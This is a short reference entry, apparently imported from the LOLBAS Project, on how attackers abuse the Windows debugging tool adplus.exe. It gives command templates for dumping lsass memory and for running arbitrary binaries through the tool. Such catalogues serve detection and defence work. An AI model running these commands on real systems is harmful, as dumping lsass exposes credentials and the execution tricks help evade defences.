---
title: "adplus.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, dump, execute]
---
# adplus.exe

Debugging tool included with Windows Debugging Tools

## How attackers use it
- **Dump** (T1003.001): Creates a memory dump of the lsass process
  `adplus.exe -hang -pn lsass.exe -o {PATH_ABSOLUTE:folder} -quiet`
- **Execute** (T1127): Execute arbitrary commands using adplus config file (see Resources section for a sample file).
  `adplus.exe -c {PATH:.xml}`
- **Dump** (T1003.001): Dump process memory using adplus config file (see Resources section for a sample file).
  `adplus.exe -c {PATH:.xml}`
- **Execute** (T1127): Execute arbitrary commands and binaries from the context of adplus. Note that providing an output directory via '-o' is required.
  `adplus.exe -crash -o "{PATH_ABSOLUTE:folder}" -sc {PATH:.exe}`

## Normal locations
- `C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\adplus.exe`
- `C:\Program Files (x86)\Windows Kits\10\Debuggers\x86\adplus.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
